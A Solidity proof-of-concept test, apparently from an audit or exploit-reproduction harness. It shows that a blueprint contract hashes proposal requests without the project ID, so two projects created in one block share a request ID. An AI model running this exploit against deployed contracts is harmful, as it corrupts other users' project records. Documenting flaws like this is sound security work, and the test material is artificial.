// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory url = "https://app.crestal.network";

        vm.startPrank(user);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(pidA, param, url);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(pidB, param, url);
        vm.stopPrank();

        // proposalRequest() hashes only (timestamp, user, param, chainid) -- projectId is omitted,
        // so two distinct projects created in the same block share one requestID.
        assertEq(reqA, reqB, "proposal request IDs did not collide");

        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "projects do not share the same requestID");
        assertEq(blueprint.totalProposalRequest(), 2, "two requests counted for one ID");
    }
}

